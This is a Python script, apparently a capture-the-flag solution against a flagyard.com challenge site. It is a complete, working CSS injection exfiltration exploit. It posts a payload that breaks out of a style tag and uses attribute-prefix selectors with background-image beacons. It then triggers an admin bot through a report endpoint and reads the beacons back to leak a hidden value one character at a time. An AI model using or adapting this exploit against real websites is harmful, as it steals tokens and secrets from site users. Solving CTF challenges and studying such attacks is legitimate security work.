import requests, time, sys, string

BASE = "http://k23cb3ed9be5ca4145b79cab0f5dab33a.playat.flagyard.com"
s = requests.Session()
s.get(BASE + "/")

CHARSET = string.ascii_letters + string.digits + "{}_-."
FALLBACK_CHARSET = " :/,+=!?@#$%^&*()[]|~`';\""

def esc(c):
    if c == '\\':
        return '\\\\'
    if c == '"':
        return '\\"'
    return c

def post_retry(**kwargs):
    for _ in range(6):
        try:
            return s.post(**kwargs)
        except Exception as e:
            print("retry post", e); time.sleep(2)
    raise RuntimeError("fail")

def get_retry(url):
    for _ in range(6):
        try:
            return s.get(url, timeout=15)
        except Exception as e:
            print("retry get", e); time.sleep(2)
    raise RuntimeError("fail")

def next_id():
    r = post_retry(url=BASE + "/post", data={"title": "p", "body": "p"}, allow_redirects=False)
    return int(r.headers["Location"].rsplit("/", 1)[-1])

def try_prefix(prefix, charset=CHARSET):
    nid = next_id() + 1
    rules = []
    for i, c in enumerate(charset):
        val = esc(prefix) + esc(c)
        rules.append(f'body:has(*[value^="{val}"]:not([name="id"])){{background-image:url(/px/{nid}?c={i})}}')
    css_inner = "".join(rules)
    payload = f'/* </style><style>{css_inner}</style><style> */ x{{color:red}}'
    r2 = post_retry(url=BASE + "/post", data={"title": "p", "body": "p", "css": payload}, allow_redirects=False)
    got = int(r2.headers["Location"].rsplit("/", 1)[-1])
    assert got == nid, (got, nid)
    post_retry(url=BASE + "/report", data={"id": got})
    time.sleep(3)
    data = get_retry(f"{BASE}/post/{got}/views").json()
    hits = []
    for entry in data:
        b = entry["beacon"]
        if "?c=" in b:
            idx = int(b.split("?c=")[1])
            hits.append(charset[idx])
    return hits

def main():
    prefix = sys.argv[1] if len(sys.argv) > 1 else ""
    for _ in range(100):
        hits = []
        for attempt in range(4):
            hits = try_prefix(prefix, CHARSET)
            if hits:
                break
            print(f"  no match attempt {attempt} at prefix={prefix!r}, retrying")
        if not hits:
            for attempt in range(4):
                hits = try_prefix(prefix, FALLBACK_CHARSET)
                if hits:
                    break
                print(f"  no match (fallback) attempt {attempt} at prefix={prefix!r}, retrying")
        if not hits:
            print(f"NO MATCH at prefix={prefix!r}")
            break
        if len(hits) > 1:
            print(f"multiple hits {hits} at prefix={prefix!r}, taking first")
        prefix += hits[0]
        print("progress:", repr(prefix))
        if prefix.endswith("}"):
            break
    print("FINAL:", prefix)

if __name__ == "__main__":
    main()
